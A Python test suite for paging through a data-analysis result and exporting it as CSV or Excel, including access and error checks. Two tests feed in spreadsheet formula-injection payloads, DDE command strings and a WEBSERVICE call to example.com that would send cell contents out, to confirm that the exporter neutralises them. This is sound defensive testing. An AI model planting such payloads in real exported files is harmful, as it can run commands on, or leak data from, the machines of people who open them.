"""P23: every row of a result, in the page and as a file.

The sample above a result stops at 20 rows. The user can open the rest, some rows at a
time, and download the whole table as an Excel or a CSV file. Both are read from the
stored result, and both only go to the user who asked.
"""

from __future__ import annotations

import csv
import io
import json
import threading
import unittest
from collections.abc import Callable, Iterable, Sequence
from datetime import date, datetime
from typing import Any
from uuid import uuid4

import polars as pl
from fastapi import FastAPI
from fastapi.testclient import TestClient
from openpyxl import load_workbook

from apis.analysis_executions import router
from apis.deps import current_user_id, verify_internal_secret
from scripts.data_analysis_agent.runtime.execution.results import (
    MAX_PREVIEW_ROWS,
    BlobExecutionResultReader,
    build_preview,
    publish_result,
)
from scripts.data_analysis_agent.runtime.execution.results import full_result
from scripts.data_analysis_agent.runtime.execution.results.full_result import (
    MAX_PAGE_CELLS,
    MAX_PAGE_ROWS,
    ResultTooBigError,
    csv_file,
    excel_file,
    heading,
    page_of_rows,
    rows_at_a_time,
)
from scripts.data_analysis_agent.runtime.models.executions import ExecutionMetrics
from scripts.data_analysis_agent.runtime.models.plans import PlanColumn
from scripts.data_analysis_agent.runtime.repositories.executions import (
    InMemoryExecutionRepository,
)
from scripts.data_analysis_agent.runtime.services.execution_reader import (
    ExecutionReadService,
)
from tests.test_data_analysis_answer_path import _plan_with_steps, _well_behaved_model
from tests.test_data_analysis_artifact_storage import InMemoryBlobStore
from tests.test_data_analysis_charts import _totals
from tests.test_data_analysis_phase9_execution_api import (
    _FakeRunService,
    _execution,
    _run,
)
from tests.whole_backend import (
    Question,
    ask_the_backend,
    notes_of,
    read_of,
    rows_of,
)


def _columns(**columns: str | tuple[str, str]) -> tuple[PlanColumn, ...]:
    """Make columns by key. The label is the key in words: "Total sales"."""

    made = []
    for key, kind in columns.items():
        data_type, unit = (kind, None) if isinstance(kind, str) else kind
        label = key.replace("_", " ").capitalize()
        made.append(PlanColumn(key=key, label=label, data_type=data_type, unit=unit))
    return tuple(made)


def _read_csv(content: bytes) -> list[list[str]]:
    """Read a CSV file the way a spreadsheet does."""

    return list(csv.reader(io.StringIO(content.decode("utf-8-sig"))))


def _read_excel(content: bytes) -> list[list[Any]]:
    """Return the cells of the file's sheet. A day comes back as a day."""

    workbook = load_workbook(io.BytesIO(content))
    (sheet,) = workbook.worksheets
    return [
        [
            cell.value.date() if isinstance(cell.value, datetime) else cell.value
            for cell in row
        ]
        for row in sheet.iter_rows()
    ]


# ----------------------------------------------------------------------- the rules


_ORDERS = _columns(order="string", region="string", sales="decimal")


def _orders(count: int) -> list[tuple[Any, ...]]:
    return [
        (f"{number:05d}", ("North", "South")[number % 2], 10.5 + number)
        for number in range(count)
    ]


class RowsOfTheFullResultTests(unittest.TestCase):
    """Some rows at a time, written like the sample."""

    def test_the_rows_come_some_at_a_time(self) -> None:
        orders = _orders(45)
        first = page_of_rows(iter(orders), _ORDERS, row_count=45, limit=20)
        second = page_of_rows(iter(orders), _ORDERS, row_count=45, offset=20, limit=20)
        last = page_of_rows(iter(orders), _ORDERS, row_count=45, offset=40, limit=20)

        self.assertEqual(
            [(page.offset, len(page.rows), page.next_offset) for page in (first, second, last)],
            [(0, 20, 20), (20, 20, 40), (40, 5, None)],
        )
        self.assertEqual({page.row_count for page in (first, second, last)}, {45})
        self.assertEqual(first.columns, ("order", "region", "sales"))
        self.assertEqual(
            [*first.rows, *second.rows, *last.rows],
            [
                {"order": order, "region": region, "sales": sales}
                for order, region, sales in orders
            ],
        )

    def test_a_result_that_ends_with_the_page_has_no_next_rows(self) -> None:
        for count in (0, 1, 20):
            with self.subTest(rows=count):
                page = page_of_rows(iter(_orders(count)), _ORDERS, row_count=count, limit=20)

                self.assertEqual((len(page.rows), page.next_offset), (count, None))

    def test_one_row_more_than_fits_is_on_the_next_page(self) -> None:
        page = page_of_rows(iter(_orders(21)), _ORDERS, row_count=21, limit=20)

        self.assertEqual((len(page.rows), page.next_offset), (20, 20))

    def test_past_the_last_row_there_is_nothing(self) -> None:
        page = page_of_rows(iter(_orders(5)), _ORDERS, row_count=5, offset=5)

        self.assertEqual((page.rows, page.next_offset, page.row_count), ((), None, 5))

    def test_no_more_than_200_rows_at_a_time(self) -> None:
        page = page_of_rows(iter(_orders(500)), _ORDERS, row_count=500, limit=10_000)

        self.assertEqual((len(page.rows), page.next_offset), (MAX_PAGE_ROWS, MAX_PAGE_ROWS))

    def test_a_wide_result_gets_fewer_rows_at_a_time(self) -> None:
        wide = _columns(**{f"column_{number}": "integer" for number in range(400)})
        rows = [tuple(range(400))] * 120

        page = page_of_rows(iter(rows), wide, row_count=120)

        self.assertEqual(rows_at_a_time(400), MAX_PAGE_CELLS // 400)
        self.assertEqual((len(page.rows), page.next_offset), (50, 50))
        # Even the widest result moves on, one row at a time.
        self.assertEqual(rows_at_a_time(10 * MAX_PAGE_CELLS), 1)

    def test_a_result_with_more_rows_than_it_said_is_still_read_to_the_end(self) -> None:
        page = page_of_rows(iter(_orders(30)), _ORDERS, row_count=3, limit=20)

        self.assertEqual((page.row_count, page.next_offset), (21, 20))

    def test_values_are_written_like_the_sample(self) -> None:
        columns = _columns(day="date", month="period", note="string", done="boolean")
        long_text = "word " * 60
        rows = [
            (date(2025, 1, 31), "2025-01", "=SUM(A1:A9)", True),
            (None, None, "+49 170 1234567", False),
            (date(2024, 2, 29), "2025 Q1", long_text, None),
        ]

        page = page_of_rows(iter(rows), columns, row_count=3)

        self.assertEqual(
            page.rows[:2],
            (
                # A leading "=" must not go live if the table ends up in a sheet.
                {"day": "2025-01-31", "month": "2025-01", "note": "'=SUM(A1:A9)", "done": True},
                {"day": None, "month": None, "note": "+49 170 1234567", "done": False},
            ),
        )
        # The sample cuts long text without a word. Here the cut is marked.
        self.assertEqual(page.rows[2]["note"], long_text[:120] + "…")
        self.assertEqual(
            page.rows[0],
            {
                key: value
                for key, value in build_preview(
                    pl.DataFrame(
                        {
                            "day": [date(2025, 1, 31)],
                            "month": ["2025-01"],
                            "note": ["=SUM(A1:A9)"],
                            "done": [True],
                        }
                    ),
                    columns,
                )["rows"][0].items()
            },
        )


class FileOfTheFullResultTests(unittest.TestCase):
    """The whole table as a file: names above the columns, and no row left out."""

    columns = _columns(
        order="string",
        region="string",
        sales=("currency", "USD"),
        margin="percentage",
        units="integer",
        day="date",
        month="period",
        paid="boolean",
    )
    rows = [
        ("00123", "North", 1800.5, 12.5, 2, date(2025, 1, 6), "2025-01", True),
        ("00124", "South, East", 0.1 + 0.2, None, 0, None, None, False),
        ('He said "hi"', "two\nlines", -40.0, -3.25, -7, date(2024, 2, 29), "2025 Q1", None),
    ]

    def test_a_heading_has_its_unit(self) -> None:
        columns = _columns(
            sales=("currency", "USD"),
            margin="percentage",
            share=("percentage", "%"),
            units="integer",
        )
        named = PlanColumn(key="x", label="Sales in USD", data_type="currency", unit="USD")
        percent = PlanColumn(key="y", label="Margin %", data_type="percentage")

        self.assertEqual(
            [heading(column) for column in (*columns, named, percent)],
            ["Sales (USD)", "Margin (%)", "Share (%)", "Units", "Sales in USD", "Margin %"],
        )

    def test_the_csv_file_has_every_row_under_the_column_names(self) -> None:
        content = csv_file(iter(self.rows), self.columns)

        # The mark that tells Excel that the text is UTF-8.
        self.assertTrue(content.startswith(b"\xef\xbb\xbf"))
        self.assertEqual(content.count(b"\r\n"), 4)
        self.assertEqual(
            _read_csv(content),
            [
                ["Order", "Region", "Sales (USD)", "Margin (%)", "Units", "Day", "Month", "Paid"],
                ["00123", "North", "1800.5", "12.5", "2", "2025-01-06", "2025-01", "true"],
                # 0.1 + 0.2 is stored as 0.30000000000000004.
                ["00124", "South, East", "0.3", "", "0", "", "", "false"],
                ['He said "hi"', "two\nlines", "-40", "-3.25", "-7", "2024-02-29", "2025 Q1", ""],
            ],
        )

    def test_the_csv_file_never_shows_how_the_result_is_stored(self) -> None:
        columns = _columns(c_0001="string", total_sales="decimal")
        content = csv_file(iter([(None, 1.0), ("\\N", 2.0), ("", 3.0)]), columns)

        self.assertEqual(
            _read_csv(content),
            [["C 0001", "Total sales"], ["", "1"], ["\\N", "2"], ["", "3"]],
        )

    def test_a_month_without_a_year_is_written_by_its_name(self) -> None:
        """A sheet without years stores February as "month-02". The page writes its name."""

        columns = _columns(month="period", note="string")
        rows = [
            ("month-02", "month-02"),
            ("month-12", "x"),
            # These are fine as they are. A month with its year sorts by time this way.
            ("2025-02", "x"),
            ("2025 Q1", "x"),
            ("month-13", "x"),
            (None, "x"),
        ]
        written = [
            ["February", "month-02"],
            ["December", "x"],
            ["2025-02", "x"],
            ["2025 Q1", "x"],
            ["month-13", "x"],
        ]

        in_csv = _read_csv(csv_file(iter(rows), columns))
        in_excel = _read_excel(excel_file(iter(rows), columns, row_count=len(rows)))

        self.assertEqual(in_csv[1:], [*written, ["", "x"]])
        self.assertEqual(in_excel[1:], [*written, [None, "x"]])

    def test_a_row_that_does_not_fit_its_columns_is_never_written(self) -> None:
        columns = _columns(region="string", total_sales="decimal")

        with self.assertRaises(ValueError):
            csv_file(iter([("North", 1.0, "one too many")]), columns)
        with self.assertRaises(ValueError):
            excel_file(iter([("North",)]), columns, row_count=1)

    def test_text_in_a_csv_file_can_never_run_as_a_formula(self) -> None:
        columns = (PlanColumn(key="note", label="=HYPERLINK(1)", data_type="string"),)
        texts = [
            "=1+1",
            "=cmd|' /C calc'!A0",
            "+cmd|' /C calc'!A0",
            "-2+3+cmd|' /C calc'!A0",
            "@SUM(1+1)*cmd|' /C calc'!A0",
            '+WEBSERVICE("http://example.com/"&A1)',
            # These do nothing, so they stay as the user wrote them.
            "+49 170 1234567",
            "-",
            "ana@example.com",
            "A-17",
        ]

        (header, *rows) = _read_csv(csv_file(iter([(text,) for text in texts]), columns))

        self.assertEqual(header, ["'=HYPERLINK(1)"])
        self.assertEqual(
            [row[0] for row in rows],
            [*(f"'{text}" for text in texts[:6]), *texts[6:]],
        )

    def test_the_excel_file_has_every_row_with_the_type_of_its_column(self) -> None:
        content = excel_file(iter(self.rows), self.columns, row_count=3)

        self.assertEqual(
            _read_excel(content),
            [
                ["Order", "Region", "Sales (USD)", "Margin (%)", "Units", "Day", "Month", "Paid"],
                # The order number is text, so it keeps its zeros.
                ["00123", "North", 1800.5, 12.5, 2, date(2025, 1, 6), "2025-01", True],
                # 0.1 + 0.2 is stored as 0.30000000000000004. Excel keeps 15 digits.
                ["00124", "South, East", 0.3, None, 0, None, None, False],
                ['He said "hi"', "two\nlines", -40, -3.25, -7, date(2024, 2, 29), "2025 Q1", None],
            ],
        )
        sheet = load_workbook(io.BytesIO(content))["Result"]
        self.assertEqual(sheet.freeze_panes, "A2")
        self.assertTrue(all(cell.font.bold for cell in sheet[1]))
        self.assertEqual(
            (sheet["C2"].number_format, sheet["F2"].number_format, sheet["E2"].number_format),
            ("#,##0.00", "yyyy-mm-dd", "General"),
        )

    def test_text_in_an_excel_file_is_stored_as_text(self) -> None:
        columns = (PlanColumn(key="note", label="=HYPERLINK(1)", data_type="string"),)
        texts = ["=1+1", "=cmd|' /C calc'!A0", "+49 170 1234567", "-", "00123", "1e5", "TRUE"]

        content = excel_file(iter([(text,) for text in texts]), columns, row_count=len(texts))

        sheet = load_workbook(io.BytesIO(content))["Result"]
        cells = [row[0] for row in sheet.iter_rows()]
        # Exactly what the user wrote, with no apostrophe: nothing is calculated.
        self.assertEqual([cell.value for cell in cells], ["=HYPERLINK(1)", *texts])
        self.assertEqual({cell.data_type for cell in cells}, {"s"})

    def test_the_excel_file_leaves_out_what_excel_cannot_store(self) -> None:
        columns = _columns(note="string")
        rows = [("bell\x07 and\x00 null",), ("x" * 40_000,), ("tab\tand\nline",)]

        cells = _read_excel(excel_file(iter(rows), columns, row_count=3))

        self.assertEqual(cells[1], ["bell and null"])
        self.assertEqual(len(cells[2][0]), 32_767)
        self.assertEqual(cells[3], ["tab\tand\nline"])

    def test_an_empty_result_is_a_file_with_only_the_column_names(self) -> None:
        columns = _columns(region="string", total_sales="decimal")

        self.assertEqual(_read_csv(csv_file(iter(()), columns)), [["Region", "Total sales"]])
        self.assertEqual(
            _read_excel(excel_file(iter(()), columns, row_count=0)),
            [["Region", "Total sales"]],
        )

    def test_a_result_that_is_too_big_for_excel_says_so(self) -> None:
        columns = _columns(region="string")
        for name, limit in (("MAX_EXCEL_ROWS", 2), ("MAX_EXCEL_CELLS", 2)):
            with self.subTest(name):
                original = getattr(full_result, name)
                setattr(full_result, name, limit)
                try:
                    with self.assertRaisesRegex(ResultTooBigError, "Download it as CSV"):
                        excel_file(iter([("North",)] * 3), columns, row_count=3)
                    # Also when the result has more rows than it said.
                    with self.assertRaises(ResultTooBigError):
                        excel_file(iter([("North",)] * 3), columns, row_count=1)
                finally:
                    setattr(full_result, name, original)
        # The same rows fit in a CSV file.
        self.assertEqual(len(_read_csv(csv_file(iter([("North",)] * 3), columns))), 4)

    def test_a_file_that_stops_halfway_leaves_nothing_behind(self) -> None:
        from openpyxl.worksheet import _writer

        def rows() -> Iterable[tuple[Any, ...]]:
            yield ("North",)
            raise OSError("the stored result ends here")

        before = list(_writer.ALL_TEMP_FILES)
        with self.assertRaises(OSError):
            excel_file(rows(), _columns(region="string"), row_count=2)

        self.assertEqual(list(_writer.ALL_TEMP_FILES), before)


# ---------------------------------------------------------------------- the routes


_PRIVATE = _columns(order_number="string", phone="string", email="string", sales="decimal")


def _private_rows(count: int) -> list[tuple[Any, ...]]:
    return [
        (f"ORD-{number:04d}", f"+49 170 {1234567 + number}", f"user{number}@example.com", number * 1.5)
        for number in range(count)
    ]


class FullResultRouteTests(unittest.IsolatedAsyncioTestCase):
    """The stored result, read back through the two routes."""

    async def _published(
        self,
        rows: Sequence[Sequence[Any]],
        columns: tuple[PlanColumn, ...] = _PRIVATE,
        *,
        run_id: str | None = None,
    ) -> None:
        self.store = InMemoryBlobStore()
        self.repository = InMemoryExecutionRepository()
        self.run_id = run_id or str(uuid4())
        frame = pl.DataFrame(
            {column.key: [row[at] for row in rows] for at, column in enumerate(columns)},
            schema={
                column.key: {
                    "string": pl.Utf8,
                    "period": pl.Utf8,
                    "decimal": pl.Float64,
                    "integer": pl.Int64,
                    "date": pl.Date,
                    "boolean": pl.Boolean,
                }[column.data_type.value]
                for column in columns
            },
        )
        reserved = await self.repository.reserve(_execution(run_id=self.run_id))
        started = await self.repository.start(
            execution=reserved,
            worker_id="worker-1",
            fencing_token=1,
        )
        bundle = await publish_result(
            store=self.store,
            workspace_id="workspace-1",
            execution_key=reserved.execution_key,
            frame=frame,
            columns=columns,
            content_hash="f" * 64,
            lineage={},
            preview=build_preview(frame, columns),
        )
        self.execution = await self.repository.publish(
            execution=started,
            content_hash="f" * 64,
            columns=columns,
            artifacts=bundle.artifacts,
            metrics=ExecutionMetrics(output_rows=len(rows), output_columns=len(columns)),
        )

    def _page(
        self,
        *,
        user_id: str = "user-1",
        run_id: str | None = None,
        reader: object = "the real one",
    ) -> TestClient:
        run = _run(run_id=run_id or self.run_id, execution_id=self.execution.execution_id)
        app = FastAPI()
        app.include_router(router)
        app.state.analysis_run_service = _FakeRunService(run)
        app.state.analysis_execution_reader = ExecutionReadService(
            repository=self.repository,
            preview_reader=BlobExecutionResultReader(self.store),
            result_reader=(
                BlobExecutionResultReader(self.store)
                if reader == "the real one"
                else reader
            ),
        )
        app.dependency_overrides[current_user_id] = lambda: user_id
        app.dependency_overrides[verify_internal_secret] = lambda: None
        return TestClient(app)

    def _address(self, more: str, run_id: str | None = None) -> str:
        return f"/analysis/runs/{run_id or self.run_id}/execution/{more}"

    async def test_the_rows_after_the_sample_can_be_read(self) -> None:
        rows = _private_rows(45)
        await self._published(rows)

        with self._page() as page:
            sample = page.get(self._address("preview")).json()
            read = [
                page.get(self._address(f"rows?offset={offset}&limit=20"))
                for offset in (0, 20, 40)
            ]

        self.assertEqual(
            (sample["preview"]["preview_row_count"], sample["preview"]["truncated"]),
            (MAX_PREVIEW_ROWS, True),
        )
        self.assertEqual([reply.status_code for reply in read], [200, 200, 200])
        self.assertEqual({reply.headers["cache-control"] for reply in read}, {"no-store"})
        bodies = [reply.json() for reply in read]
        # The same result as the sample's, so the page can show both together.
        self.assertEqual(
            {(body["execution_id"], body["content_hash"]) for body in bodies},
            {(self.execution.execution_id, sample["content_hash"])},
        )
        self.assertEqual(
            [(body["page"]["offset"], body["page"]["next_offset"]) for body in bodies],
            [(0, 20), (20, 40), (40, None)],
        )
        keys = [column.key for column in _PRIVATE]
        self.assertEqual(
            [[row[key] for key in keys] for body in bodies for row in body["page"]["rows"]],
            [list(row) for row in rows],
        )
        # The first rows are the sample's rows.
        self.assertEqual(bodies[0]["page"]["rows"], sample["preview"]["rows"])

    async def test_without_an_offset_the_first_200_rows_come(self) -> None:
        await self._published(_private_rows(250))

        with self._page() as page:
            body = page.get(self._address("rows")).json()

        self.assertEqual(
            (body["page"]["row_count"], len(body["page"]["rows"]), body["page"]["next_offset"]),
            (250, 200, 200),
        )

    async def test_a_result_of_20_rows_one_row_and_no_rows(self) -> None:
        for count in (20, 1, 0):
            with self.subTest(rows=count):
                await self._published(_private_rows(count))

                with self._page() as page:
                    body = page.get(self._address("rows")).json()
                    csv_reply = page.get(self._address("download?format=csv"))
                    excel_reply = page.get(self._address("download?format=xlsx"))

                self.assertEqual(
                    (body["page"]["row_count"], len(body["page"]["rows"]), body["page"]["next_offset"]),
                    (count, count, None),
                )
                self.assertEqual(len(_read_csv(csv_reply.content)), count + 1)
                self.assertEqual(len(_read_excel(excel_reply.content)), count + 1)

    async def test_the_users_own_private_values_are_shown(self) -> None:
        """P38: they only go to the page of the user who asked."""

        rows = _private_rows(3)
        await self._published(rows)

        with self._page() as page:
            shown = page.get(self._address("rows")).json()["page"]["rows"]
            in_csv = _read_csv(page.get(self._address("download?format=csv")).content)
            in_excel = _read_excel(page.get(self._address("download?format=xlsx")).content)

        self.assertEqual(shown[1]["phone"], "+49 170 1234568")
        self.assertEqual(shown[1]["email"], "user1@example.com")
        self.assertEqual(in_csv[2][:3], ["ORD-0001", "+49 170 1234568", "user1@example.com"])
        self.assertEqual(in_excel[2][:3], ["ORD-0001", "+49 170 1234568", "user1@example.com"])
        self.assertNotIn("[redacted]", str([shown, in_csv, in_excel]))

    async def test_the_file_is_the_whole_result_under_its_column_names(self) -> None:
        rows = _private_rows(450)
        await self._published(rows)

        with self._page() as page:
            csv_reply = page.get(self._address("download?format=csv"))
            excel_reply = page.get(self._address("download?format=xlsx"))
            by_default = page.get(self._address("download"))

        header = ["Order number", "Phone", "Email", "Sales"]
        self.assertEqual(
            (csv_reply.status_code, csv_reply.headers["content-type"]),
            (200, "text/csv; charset=utf-8"),
        )
        self.assertEqual(
            (csv_reply.headers["content-disposition"], csv_reply.headers["cache-control"]),
            ('attachment; filename="result.csv"', "no-store"),
        )
        self.assertEqual(csv_reply.headers["x-content-type-options"], "nosniff")
        self.assertEqual(
            _read_csv(csv_reply.content),
            [header, *([a, b, c, format(d, ".15g")] for a, b, c, d in rows)],
        )
        self.assertEqual(
            (excel_reply.status_code, excel_reply.headers["content-type"]),
            (
                200,
                "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
            ),
        )
        self.assertEqual(
            excel_reply.headers["content-disposition"],
            'attachment; filename="result.xlsx"',
        )
        self.assertEqual(_read_excel(excel_reply.content), [header, *map(list, rows)])
        # Excel is what the page asks for first.
        self.assertEqual(by_default.headers["content-type"], excel_reply.headers["content-type"])
        # Nothing of how the result is stored.
        for content in (csv_reply.content, by_default.content):
            self.assertNotIn(b"order_number", content)

    async def test_empty_cells_and_text_that_looks_like_the_stored_form(self) -> None:
        columns = _columns(note="string", day="date", count="integer", done="boolean")
        rows = [
            (None, None, None, None),
            ("", date(2025, 3, 1), 0, False),
            ("\\N", date(2025, 3, 2), -1, True),
            ("\\back", None, 7, None),
            ('a "quoted", value\nover two lines', None, 8, None),
        ]
        await self._published(rows, columns)

        with self._page() as page:
            shown = page.get(self._address("rows")).json()["page"]["rows"]
            in_csv = _read_csv(page.get(self._address("download?format=csv")).content)
            in_excel = _read_excel(page.get(self._address("download?format=xlsx")).content)

        self.assertEqual(
            [[row[key] for key in ("note", "day", "count", "done")] for row in shown],
            [
                [None, None, None, None],
                ["", "2025-03-01", 0, False],
                ["\\N", "2025-03-02", -1, True],
                ["\\back", None, 7, None],
                ['a "quoted", value\nover two lines', None, 8, None],
            ],
        )
        self.assertEqual(
            in_csv[1:],
            [
                ["", "", "", ""],
                ["", "2025-03-01", "0", "false"],
                ["\\N", "2025-03-02", "-1", "true"],
                ["\\back", "", "7", ""],
                ['a "quoted", value\nover two lines', "", "8", ""],
            ],
        )
        self.assertEqual(
            in_excel[1:],
            [
                [None, None, None, None],
                # Excel has no empty text: a cell with nothing in it is empty.
                [None, date(2025, 3, 1), 0, False],
                ["\\N", date(2025, 3, 2), -1, True],
                ["\\back", None, 7, None],
                ['a "quoted", value\nover two lines', None, 8, None],
            ],
        )

    async def test_a_calculation_that_was_done_for_an_earlier_question(self) -> None:
        """P15: the second question shows the result of the first one's calculation."""

        await self._published(_private_rows(30))
        later_question = str(uuid4())

        with self._page(run_id=later_question) as page:
            body = page.get(self._address("rows?limit=5", later_question))
            file = page.get(self._address("download?format=csv", later_question))

        self.assertEqual(body.status_code, 200, body.text)
        self.assertNotEqual(self.execution.run_id, later_question)
        self.assertEqual(body.json()["page"]["row_count"], 30)
        self.assertEqual(len(_read_csv(file.content)), 31)

    async def test_another_user_finds_nothing(self) -> None:
        await self._published(_private_rows(3))

        with self._page(user_id="user-2") as page:
            replies = [
                page.get(self._address(more))
                for more in ("rows", "download?format=csv", "download?format=xlsx")
            ]

        self.assertEqual([reply.status_code for reply in replies], [404, 404, 404])
        for reply in replies:
            self.assertEqual(reply.json(), {"detail": "Analysis execution not found"})
            self.assertNotIn(b"ORD-", reply.content)

    async def test_a_run_that_calculated_nothing_has_no_rows(self) -> None:
        await self._published(_private_rows(3))
        run = _run(run_id=str(uuid4()))
        app = FastAPI()
        app.include_router(router)
        app.state.analysis_run_service = _FakeRunService(run)
        app.state.analysis_execution_reader = ExecutionReadService(
            repository=self.repository,
            result_reader=BlobExecutionResultReader(self.store),
        )
        app.dependency_overrides[current_user_id] = lambda: "user-1"
        app.dependency_overrides[verify_internal_secret] = lambda: None

        with TestClient(app) as page:
            replies = [
                page.get(f"/analysis/runs/{run.run_id}/execution/{more}")
                for more in ("rows", "download")
            ]

        self.assertEqual([reply.status_code for reply in replies], [404, 404])

    async def test_a_calculation_that_is_not_finished_is_a_conflict(self) -> None:
        self.store = InMemoryBlobStore()
        self.repository = InMemoryExecutionRepository()
        self.run_id = str(uuid4())
        self.execution = await self.repository.reserve(_execution(run_id=self.run_id))

        with self._page() as page:
            replies = [page.get(self._address(more)) for more in ("rows", "download")]

        self.assertEqual([reply.status_code for reply in replies], [409, 409])
        self.assertEqual(
            replies[0].json(),
            {"detail": "this execution has not published a result"},
        )

    async def test_a_result_that_is_gone_is_a_conflict(self) -> None:
        await self._published(_private_rows(3))
        self.store.objects.clear()

        with self._page() as page:
            replies = [page.get(self._address(more)) for more in ("rows", "download")]

        self.assertEqual([reply.status_code for reply in replies], [409, 409])

    async def test_a_stored_file_that_cannot_be_read_is_a_conflict(self) -> None:
        await self._published(_private_rows(3))
        key = self.execution.artifacts.rows.object_key
        self.store.objects[key] = b"this is not a result"

        with self._page() as page, self.assertLogs(level="WARNING") as log:
            replies = [
                page.get(self._address(more))
                for more in ("rows", "download?format=csv", "download?format=xlsx")
            ]

        self.assertEqual([reply.status_code for reply in replies], [409, 409, 409])
        self.assertEqual(
            {reply.json()["detail"] for reply in replies},
            {"the stored result could not be read"},
        )
        # The log names the kind of error, and nothing from the table.
        self.assertEqual(
            {record.getMessage() for record in log.records},
            {"A stored result can't be read. error_code=BadGzipFile"},
        )

    async def test_a_backend_without_file_storage_says_so(self) -> None:
        await self._published(_private_rows(3))

        with self._page(reader=None) as page:
            reply = page.get(self._address("rows"))

        self.assertEqual(reply.status_code, 409)

    async def test_a_result_that_is_too_big_for_excel_names_the_other_file(self) -> None:
        await self._published(_private_rows(3))
        original = full_result.MAX_EXCEL_CELLS
        full_result.MAX_EXCEL_CELLS = 4
        try:
            with self._page() as page:
                excel_reply = page.get(self._address("download?format=xlsx"))
                csv_reply = page.get(self._address("download?format=csv"))
        finally:
            full_result.MAX_EXCEL_CELLS = original

        self.assertEqual(excel_reply.status_code, 413)
        self.assertEqual(
            excel_reply.json(),
            {"detail": "This result is too big for an Excel file. Download it as CSV."},
        )
        self.assertEqual(csv_reply.status_code, 200)

    async def test_what_the_page_sends_is_checked(self) -> None:
        await self._published(_private_rows(3))

        with self._page() as page:
            replies = {
                more: page.get(self._address(more)).status_code
                for more in (
                    "rows?offset=-1",
                    "rows?offset=one",
                    "rows?limit=0",
                    "rows?limit=201",
                    "rows?offset=10000001",
                    "download?format=pdf",
                    "download?format=",
                )
            }
            malformed = page.get("/analysis/runs/not-a-run/execution/rows").status_code
            written = page.post(self._address("rows")).status_code

        self.assertEqual(set(replies.values()), {422}, replies)
        self.assertEqual((malformed, written), (422, 405))

    async def test_a_big_result_is_read_without_stopping_the_backend(self) -> None:
        """The rows are unpacked in another thread, so other requests go on."""

        await self._published(_private_rows(3))
        threads: list[str] = []

        class Watched(BlobExecutionResultReader):
            async def read(self, execution: Any) -> Any:
                result = await super().read(execution)

                def rows() -> Iterable[tuple[Any, ...]]:
                    threads.append(threading.current_thread().name)
                    yield from result.rows

                return type(result)(
                    columns=result.columns,
                    row_count=result.row_count,
                    rows=rows(),
                )

        with self._page(reader=Watched(self.store)) as page:
            page.get(self._address("rows"))
            page.get(self._address("download?format=csv"))
            page.get(self._address("download?format=xlsx"))

        self.assertEqual(len(threads), 3)
        for name in threads:
            self.assertTrue(name.startswith("asyncio_"), name)


# ------------------------------------------------------------------ the whole path


_LONG_LIST = (
    ("Order", "Region", "Phone", "Sales"),
    *(
        (
            f"A-{number:04d}",
            ("North", "South", "East")[number % 3],
            f"+49 170 {1234567 + number}",
            100 + number,
        )
        for number in range(64)
    ),
)
_MANY_PRODUCTS = (
    ("Product", "Region", "Sales"),
    *((f"Product {number:02d}", "North", 100 + (number * 7) % 45) for number in range(45)),
    # Two sales of the same product.
    ("Product 00", "South", 50.5),
)
_NO_SALARIES = (("Region", "Sales"), ("North", 1), ("South", 2))
# Months by name, in a sheet that has no years.
_MONTHS_BY_NAME = (
    ("Month", "Sales"),
    ("Jan", 100),
    ("Feb", 200),
    ("Jan", 50),
    ("Dec", 10),
)
_ALL_OF_IT = ("/execution/rows", "/execution/download?format=csv", "/execution/download?format=xlsx")


def _everything(context: dict[str, Any]) -> dict[str, Any]:
    sheet = context["input_datasets"][0]
    return _plan_with_steps(
        {
            "kind": "select_columns",
            "column_keys": [item["key"] for item in sheet["columns"]],
            "expected_schema": sheet["columns"],
        },
        sheet=sheet,
    )


_REPLIES: dict[str, Callable[[dict[str, Any]], dict[str, Any]]] = {
    "Show all orders": _everything,
    "List every order": _everything,
    "Compare sales by product": lambda context: _totals(
        context["input_datasets"][0],
        "Product",
    ),
    "Compare sales by month": lambda context: _totals(
        context["input_datasets"][0],
        "Month",
    ),
    "What is the average salary?": lambda _context: {
        "cannot_answer": "The sheet has no column with salaries."
    },
}


def _scripted_planner(question: dict[str, Any]) -> dict[str, Any]:
    if "planning_context" not in question:
        return _well_behaved_model(question)
    return _REPLIES[question["planning_context"]["prompt"]](question["planning_context"])


_QUESTIONS = {
    "a long list": Question(
        "Show all orders",
        _LONG_LIST,
        workbook="orders",
        also_read=(*_ALL_OF_IT, "/execution/rows?offset=60&limit=20"),
    ),
    # The same calculation again: it is reused, and not done a second time.
    "the same list again": Question(
        "List every order",
        _LONG_LIST,
        workbook="orders",
        also_read=_ALL_OF_IT,
    ),
    "45 totals": Question("Compare sales by product", _MANY_PRODUCTS, also_read=_ALL_OF_IT),
    "months by name": Question(
        "Compare sales by month",
        _MONTHS_BY_NAME,
        also_read=_ALL_OF_IT,
    ),
    "edit mode": Question(
        "Show all orders",
        _LONG_LIST,
        mode="edit",
        also_read=_ALL_OF_IT,
    ),
    "no answer": Question(
        "What is the average salary?",
        _NO_SALARIES,
        also_read=_ALL_OF_IT,
    ),
}


class WholeFullResultPathTests(unittest.TestCase):
    """The page's request, the real backend and MongoDB, and every row of the answer."""

    answers: dict[str, dict[str, Any]]

    @classmethod
    def setUpClass(cls) -> None:
        cls.answers = ask_the_backend(_QUESTIONS, _scripted_planner)

    def _rows(self, name: str, address: str = "/execution/rows") -> list[list[Any]]:
        status, _headers, content = read_of(self.answers[name], address)
        self.assertEqual(status, 200, content)
        page = json.loads(content)["page"]
        return [[row[key] for key in page["columns"]] for row in page["rows"]]

    def test_the_sample_stops_at_20_rows_and_the_rest_can_be_read(self) -> None:
        answer = self.answers["a long list"]
        expected = [list(row) for row in _LONG_LIST[1:]]

        self.assertEqual(len(rows_of(answer)), 20)
        self.assertTrue(answer["result"]["preview"]["truncated"])
        self.assertEqual(self._rows("a long list"), expected)
        self.assertEqual(
            self._rows("a long list", "/execution/rows?offset=60&limit=20"),
            expected[60:],
        )
        # The first rows are the ones that the sample shows.
        self.assertEqual(self._rows("a long list")[:20], rows_of(answer))

    def test_both_files_hold_every_row_under_the_names_of_the_sheet(self) -> None:
        answer = self.answers["a long list"]
        header = ["Order", "Region", "Phone", "Sales"]

        status, headers, content = read_of(answer, "/execution/download?format=csv")
        self.assertEqual((status, headers["content-type"]), (200, "text/csv; charset=utf-8"))
        self.assertEqual(
            _read_csv(content),
            [header, *([a, b, c, str(d)] for a, b, c, d in _LONG_LIST[1:])],
        )

        status, headers, content = read_of(answer, "/execution/download?format=xlsx")
        self.assertEqual(status, 200)
        self.assertEqual(_read_excel(content), [header, *map(list, _LONG_LIST[1:])])

